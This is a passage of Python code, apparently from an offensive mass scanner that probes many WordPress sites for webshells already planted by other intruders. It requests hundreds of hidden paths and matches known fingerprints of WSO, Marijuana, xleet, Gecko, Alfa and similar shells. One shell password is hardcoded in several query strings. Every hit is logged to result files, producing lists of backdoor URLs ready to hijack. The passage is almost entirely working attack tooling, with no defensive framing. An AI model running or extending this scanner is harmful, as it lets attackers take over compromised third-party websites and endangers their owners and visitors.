        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/customize/plugins.php\n')
            
        check = requests.get(url_http + '/wp-includes/SimplePie/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/SimplePie/plugins.php\n')
            
        check = requests.get(url_http + '/wp-admin/css/colors/blue/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/css/colors/blue/plugins.php\n')
            
        check = requests.get(url_http + '/wp-content/themes/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/themes/plugins.php\n')
            
        check = requests.get(url_http + '/wp-includes/ID3/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/ID3/plugins.php\n')
            
    except Exception as e:
        failed(url_http)
 
def checkkrocotesempat(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-admin/css/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/css/plugins.php\n')
            
        check = requests.get(url_http + '/wp-admin/includes/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/includes/plugins.php\n')
            
        check = requests.get(url_http + '/wp-admin/network/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/network/plugins.php\n')
            
        check = requests.get(url_http + '/wp-admin/images/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/images/plugins.php\n')
            
        check = requests.get(url_http + '/wp-admin/maint/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/maint/plugins.php\n')
            
        check = requests.get(url_http + '/wp-admin/images/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/images/plugins.php\n')
            
        check = requests.get(url_http + '/wp-content/upgrade/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/upgrade/plugins.php\n')
            
        check = requests.get(url_http + '/images/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/images/plugins.php\n')
            
        check = requests.get(url_http + '/css/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/css/plugins.php\n')
            
        check = requests.get(url_http + '/wp-includes/fonts/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/fonts/plugins.php\n')
            
        check = requests.get(url_http + '/wp-includes/pomo/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/pomo/plugins.php\n')
            
        check = requests.get(url_http + '/.tmb/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.tmb/plugins.php\n')
            
        check = requests.get(url_http + '/wp-includes/IXR/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/IXR/plugins.php\n')
            
        check = requests.get(url_http + '/.well-known/pki-validation/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/pki-validation/plugins.php\n')
            
        check = requests.get(url_http + '/cgi-bin/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/cgi-bin/plugins.php\n')
            
        check = requests.get(url_http + '/wp-includes/random_compat/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/random_compat/plugins.php\n')
            
        check = requests.get(url_http + '/wp-content/languages/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/languages/plugins.php\n')
        
    except Exception as e:
        failed(url_http)
        
def checkkroco(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp.php\n')
            
        check = requests.get(url_http + '/wp-content/uploads/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/uploads/wso112233.php\n')

        check = requests.get(url_http + '/wp-content/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/wso112233.php\n')

        check = requests.get(url_http + '/wp-includes/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/wso112233.php\n')

        check = requests.get(url_http + '/wp-admin/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/wso112233.php\n')

        check = requests.get(url_http + '/wp-content/themes/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/themes/wso112233.php\n')

        check = requests.get(url_http + '/.well-known/shell20211028.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/shell20211028.php\n')

        check = requests.get(url_http + '/.well-knownold/shell20211028.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-knownold/shell20211028.php\n')

        check = requests.get(url_http + '/.well-known/acme-challenge/shell20211028.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/acme-challenge/shell20211028.php\n')

        check = requests.get(url_http + '/.well-known/pkivalidation/shell20211028.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/pkivalidation/shell20211028.php\n')

        check = requests.get(url_http + '/wp-content/plugins/shell20211028.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/plugins/shell20211028.php\n')

        check = requests.get(url_http + '/wp-content/uploads/shell20211028.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/uploads/shell20211028.php\n')
            
        check = requests.get(url_http + '/wp-content/shell20211028.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/shell20211028.php\n')

        check = requests.get(url_http + '/wp-includes/shell20211028.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/shell20211028.php\n')

        check = requests.get(url_http + '/wp-admin/shell20211028.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/shell20211028.php\n')

        check = requests.get(url_http + '/wp-content/themes/shell20211028.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/themes/shell20211028.php\n')

        check = requests.get(url_http + '/wp-admin/css/colors/coffee/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'input type="submit" name="submit" value="  >>"' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/css/colors/coffee/index.php\n')

        check = requests.get(url_http + '/repeater.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'input type="submit" name="submit" value="  >>"' in check.text or 'Yanz Webshell!' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/repeater.php\n')

        check = requests.get(url_http + '/wp-content/plugins/hellopress/wp_filemanager.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'PHP File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-content/plugins/hellopress/wp_filemanager.php\n')
    
        check = requests.get(url_http + '/rindex.php?action=add', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '[ok]' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/rindex.php?action=add\n')
      
    except Exception as e:
        failed(url_http)

def checkkrocodua(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-mail.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-mail.php\n')

        check = requests.get(url_http + '/filefuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text or '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succesfuns(url_http)
            open('results/funs.txt', 'a').write(url_http + '/filefuns.php\n')
        
        check = requests.get(url_http + '/wp-content/themes/mero-magazine/ws.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/themes/mero-magazine/ws.php\n')
              
        check = requests.get(url_http + '/wp-commentin.php?pass=f0aab4595a024d626315fb786dce8282', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-commentin.php?pass=f0aab4595a024d626315fb786dce8282\n')
            
        check = requests.get(url_http + '/wp/wp-commentin.php?pass=f0aab4595a024d626315fb786dce8282', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp/wp-commentin.php?pass=f0aab4595a024d626315fb786dce8282\n')
            
        check = requests.get(url_http + '/wordpress/wp-commentin.php?pass=f0aab4595a024d626315fb786dce8282', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wordpress/wp-commentin.php?pass=f0aab4595a024d626315fb786dce8282\n')
            
        check = requests.get(url_http + '/blog/wp-commentin.php?pass=f0aab4595a024d626315fb786dce8282', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/blog/wp-commentin.php?pass=f0aab4595a024d626315fb786dce8282\n')
           
        check = requests.get(url_http + '/wp-content/themes/astra/mar.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-content/themes/astra/mar.php\n')

        check = requests.get(url_http + '/wp-content/plugins/simple-google-recaptcha/recaptcha.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/simple-google-recaptcha/recaptcha.php\n')
            
        check = requests.get(url_http + '/wp-includes/SimplePie/IRI-stream.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-includes/SimplePie/IRI-stream.php\n')

        check = requests.get(url_http + '/woh.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '[ HOME SHELL ]' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/woh.php\n')
            
        check = requests.get(url_http + '/edit.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<h1>Hunter Neel</h1>' in check.text or '<title>000</title>' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/edit.php\n')
           
        check = requests.get(url_http + '/pi.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<h1>Mad Tools Shell</h1>' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/pi.php\n')
                                 
        check = requests.get(url_http + '/include.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<span>Upload file:</span>' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/include.php\n')
            
        check = requests.get(url_http + '/cjfuns.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succesfuns(url_http)
            open('results/funs.txt', 'a').write(url_http + '/cjfuns.php\n')
            
        check = requests.get(url_http + '/.well-known/acme-challenge/index.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '>Upload: <input type="hidden" value="100000000" name="MAX_FILE_SIZE"><input type="file" name="upfile" id="ltb">' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/.well-known/acme-challenge/index.php\n')

        check = requests.get(url_http + '/wp-content/plugins/db-toolkit/dbtoolkit_import.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text or '-rw-r--r--' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/db-toolkit/dbtoolkit_import.php\n')
            
        check = requests.get(url_http + '/.well-known/fierzashell.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/fierzashell.php\n')

        check = requests.get(url_http + '/.well-known/worm0.PhP7', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/worm0.PhP7\n')

        check = requests.get(url_http + '/.tmb/worm0.PhP7', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.tmb/worm0.PhP7\n')
      
    except Exception as e:
        failed(url_http)

def checkkrocotiga(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/.well-known/acme-challenge/iR7SzrsOUEP.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/.well-known/acme-challenge/iR7SzrsOUEP.php\n')
            
        check = requests.get(url_http + '/wp-admin/js/widgets/users.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text or '<title>||TINY SHELL ||</title>' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '-rw-r--r--' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/wp-admin/js/widgets/users.php\n')

        check = requests.get(url_http + '/xleet-shell.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/xleet-shell.php\n')
            
        check = requests.get(url_http + '/wp-admin/maint/iR7SzrsOUEP.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/wp-admin/maint/iR7SzrsOUEP.php\n')
            
        check = requests.get(url_http + '/wp-admin/network/iR7SzrsOUEP.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/wp-admin/network/iR7SzrsOUEP.php\n')
            
        check = requests.get(url_http + '/wp-admin/user/iR7SzrsOUEP.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/wp-admin/user/iR7SzrsOUEP.php\n')
            
        check = requests.get(url_http + '/cgi-bin/iR7SzrsOUEP.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/cgi-bin/iR7SzrsOUEP.php\n')
            
        check = requests.get(url_http + '/wp-includes/block-supports/themes.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/wp-includes/block-supports/themes.php\n')

        check = requests.get(url_http + '/wp-includes/IXR/themes.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/wp-includes/IXR/themes.php\n')

        check = requests.get(url_http + '/cgi-bin/themes.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/cgi-bin/themes.php\n')

        check = requests.get(url_http + '/wp-includes/pomo/themes.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/wp-includes/pomo/themes.php\n')            
          
        check = requests.get(url_http + '/gelay.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Gel4y' in check.text:
            succesmini(url_http)
            open('results/mini.txt', 'a').write(url_http + '/gelay.php\n')

        check = requests.get(url_http + '/cgi-bin/moon.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<title>Gel4y' in check.text:
            succesmini(url_http)
            open('results/mini.txt', 'a').write(url_http + '/cgi-bin/moon.php\n')
            
        check = requests.get(url_http + '/al.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succesalfa(url_http)
            open('results/alfa.txt', 'a').write(url_http + '/al.php\n')

        check = requests.get(url_http + '/wso112233.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wso112233.php\n')
  
        check = requests.get(url_http + '/adminfuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text or '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succeswso(url_http)
            open('results/funs.txt', 'a').write(url_http + '/adminfuns.php\n')
            
        check = requests.get(url_http + '/edit.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/edit.php\n')

        check = requests.get(url_http + '/thoms.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/thoms.php\n')
            
        check = requests.get(url_http + '/menu-header.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/menu-header.php\n')
                  
        check = requests.get(url_http + '/schallfuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/schallfuns.php\n')
      
    except Exception as e:
        failed(url_http)

def checkkrocoempat(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/color.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>Gecko' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/color.php\n')

        check = requests.get(url_http + '/gecko.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>Gecko' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/gecko.php\n')
            
        check = requests.get(url_http + '/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "title: 'Are you sure?'," in check.text or '<b>Yanz Webshell!</b>' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/about.php\n')

        check = requests.get(url_http + '/install.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if "title: 'Are you sure?'," in check.text or '<b>Yanz Webshell!</b>' in check.text or 'Mr.Combet' in check.text or '-rw-r--r--' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/install.php\n')
            
        check = requests.get(url_http + '/wp1010.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>Gecko' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/wp1010.php\n')
                
        check = requests.get(url_http + '/becks.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>Gecko' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/becks.php\n')

        check = requests.get(url_http + '/g.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<title>Gecko' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/g.php\n')

        check = requests.get(url_http + '/wp-admin/css/colors/blue/atomlib.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-admin/css/colors/blue/atomlib.php\n')

        check = requests.get(url_http + '/wp-admin/network/upfile.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'kill_the_net' in check.text:
            print(' -| {:<50} --> {}[Succesfully] [shell-kill]'.format(url_http, fg))
            open('results/shell-kill.txt', 'a').write(url_http + '/wp-admin/network/upfile.php\n')

        check = requests.get(url_http + '/wp-admin/.well-known/upfile.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'kill_the_net' in check.text:
            print(' -| {:<50} --> {}[Succesfully] [shell-kill]'.format(url_http, fg))
            open('results/shell-kill.txt', 'a').write(url_http + '/wp-admin/.well-known/upfile.php\n')
            
        check = requests.get(url_http + '/wp-content/plugins/wordpresss3cll/wp-login.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'C0mmand ' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/wordpresss3cll/wp-login.php\n')

        check = requests.get(url_http + '/wp-content/plugins/Cache/Cache.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'drwxr-xr-x ' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/plugins/Cache/Cache.php\n')
                        
        check = requests.get(url_http + '/wp-content/plugins/wordpresss3cll/includes.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'meta name="robots" content="noindex"><form method="post" enctype="multipart/form-data"><input type="file" name="btul"><button>Gaskan<' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/wordpresss3cll/includes.php\n')

        check = requests.get(url_http + '/owl.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Owl PHPMailer' in check.text:
            succesmailer(url_http)
            open('results/mailer.txt', 'a').write(url_http + '/owl.php\n')
            
        check = requests.get(url_http + '/xxl.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/xxl.php\n')

        check = requests.get(url_http + '/xl2023.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/xl2023.php\n')
            
        check = requests.get(url_http + '/.well-known/pki-validation/iR7SzrsOUEP.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/.well-known/pki-validation/iR7SzrsOUEP.php\n')
            
        check = requests.get(url_http + '/css/iR7SzrsOUEP.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<pre align=center><form method=post>Password<br><input type=password name=pass' in check.text:
            succesxleet(url_http)
            open('results/xleet.txt', 'a').write(url_http + '/css/iR7SzrsOUEP.php\n')
      
    except Exception as e:
        failed(url_http)

def checkkrocolima(url):
    try:
